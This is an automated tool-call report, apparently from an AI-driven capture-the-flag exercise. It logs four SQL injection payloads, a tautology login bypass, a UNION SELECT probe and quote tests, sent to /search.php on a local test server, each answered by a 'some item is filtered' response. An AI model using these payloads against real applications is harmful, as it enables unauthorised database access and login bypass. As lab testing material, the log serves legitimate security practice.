# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-2
- **Identifier**: search_post_sqli_test
- **Call ID**: 3EOoJxyVLbOsILwsVBEHqtSzMKj

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8080
body: |-
    username=admin' OR '1'='1'-- -
    username=admin' UNION SELECT NULL,NULL,NULL-- -
    username=
    username='
concurrent: 4
content-type: application/x-www-form-urlencoded
delay-seconds: 0
exclude-size: 372-372
https: auto
keyword: flag
max-body-size: 4096
method: POST
paths: |-
    /search.php
    /search.php
    /search.php
    /search.php
redirect-times: 3
regexp-match: (?i)(flag|welcome|success|error|syntax|mysql|sql|union|select)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/4] /search.php -> Status: 200, Size: 77 bytes
[info] [1/4] /search.php -> Status: 200, Size: 77 bytes
[info] [2/4] /search.php -> Status: 200, Size: 77 bytes
[info] [4/4] /search.php -> Status: 200, Size: 77 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Request #3: Found regexp '(?i)(flag|welcome|success|error|syntax|mysql|sql|union|select)' in response
[info] Request #1: Found regexp '(?i)(flag|welcome|success|error|syntax|mysql|sql|union|select)' in response
[info] Request #2: Found regexp '(?i)(flag|welcome|success|error|syntax|mysql|sql|union|select)' in response
[info] Request #4: Found regexp '(?i)(flag|welcome|success|error|syntax|mysql|sql|union|select)' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3275389918.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /search.php
Status: 200
Size: 77 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 12:48:28 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>

Regexp Match [(?i)(flag|welcome|success|error|syntax|mysql|sql|union|select)]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 77
   8 | 
   9 > You are connected successfully!<br/> <strong>some item is filtered! </strong>
                          ^~~~~~~~                                                  


--- Request #1 ---
Path: /search.php
Status: 200
Size: 77 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 12:48:28 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>

Regexp Match [(?i)(flag|welcome|success|error|syntax|mysql|sql|union|select)]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 77
   8 | 
   9 > You are connected successfully!<br/> <strong>some item is filtered! </strong>
                          ^~~~~~~~                                                  


--- Request #2 ---
Path: /search.php
Status: 200
Size: 77 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 12:48:28 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>

Regexp Match [(?i)(flag|welcome|success|error|syntax|mysql|sql|union|select)]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 77
   8 | 
   9 > You are connected successfully!<br/> <strong>some item is filtered! </strong>
                          ^~~~~~~~                                                  


--- Request #4 ---
Path: /search.php
Status: 200
Size: 77 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 12:48:28 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>

Regexp Match [(?i)(flag|welcome|success|error|syntax|mysql|sql|union|select)]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 77
   8 | 
   9 > You are connected successfully!<br/> <strong>some item is filtered! </strong>
                          ^~~~~~~~                                                  



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /search.php                                        200      77        
[info] 1      /search.php                                        200      77        
[info] 2      /search.php                                        200      77        
[info] 4      /search.php                                        200      77        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
